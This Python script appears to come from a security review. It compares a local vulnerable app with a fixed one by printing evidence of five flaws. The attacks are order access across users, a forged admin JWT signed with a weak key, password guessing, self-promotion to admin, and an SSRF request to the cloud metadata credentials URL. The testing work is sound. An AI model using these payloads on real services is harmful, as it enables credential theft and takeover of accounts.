"""Print the raw request/response evidence for each finding, vulnerable vs fixed."""
import importlib.util, pathlib, warnings
import jwt
from fastapi.testclient import TestClient

warnings.filterwarnings("ignore")
ROOT = pathlib.Path(__file__).resolve().parent.parent

def app_for(target):
    spec = importlib.util.spec_from_file_location(f"{target}_m", ROOT / f"{target}_app" / "main.py")
    m = importlib.util.module_from_spec(spec); spec.loader.exec_module(m)
    return TestClient(m.create_app())

def hdr(c, u, p):
    return {"Authorization": "Bearer " + c.post("/login", json={"username": u, "password": p}).json()["access_token"]}

for target in ("vulnerable", "fixed"):
    c = app_for(target)
    print(f"\n######## {target.upper()} ########")
    a = hdr(c, "alice", "alice-pass-1")
    r = c.get("/orders/2", headers=a)
    print("F1 alice GET /orders/2 (bob's order):", r.status_code, r.text[:90])
    forged = jwt.encode({"sub": "1"}, "secret", algorithm="HS256")
    r = c.get("/admin/users", headers={"Authorization": f"Bearer {forged}"})
    print("F2 forged admin token GET /admin/users:", r.status_code, r.text[:70])
    claims = jwt.decode(a["Authorization"].split()[1], options={"verify_signature": False})
    print("F2 claims in issued token:", claims)
    c = app_for(target); codes = []
    for g in [f"guess-{i}" for i in range(20)] + ["alice-pass-1"]:
        codes.append(c.post("/login", json={"username": "alice", "password": g}).status_code)
    print("F3 login status codes over 21 attempts:", codes)
    c = app_for(target); a = hdr(c, "alice", "alice-pass-1")
    r = c.patch("/users/me", json={"role": "admin"}, headers=a)
    print("F4 PATCH /users/me {role:admin}:", r.status_code, r.text[:110])
    r = c.get("/admin/users", headers=a)
    print("F4 then GET /admin/users:", r.status_code)
    r = c.post("/preview", json={"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/app-role"}, headers=hdr(app_for(target), "alice", "alice-pass-1") if False else a)
    print("F5 POST /preview metadata URL:", r.status_code, r.text[:100])
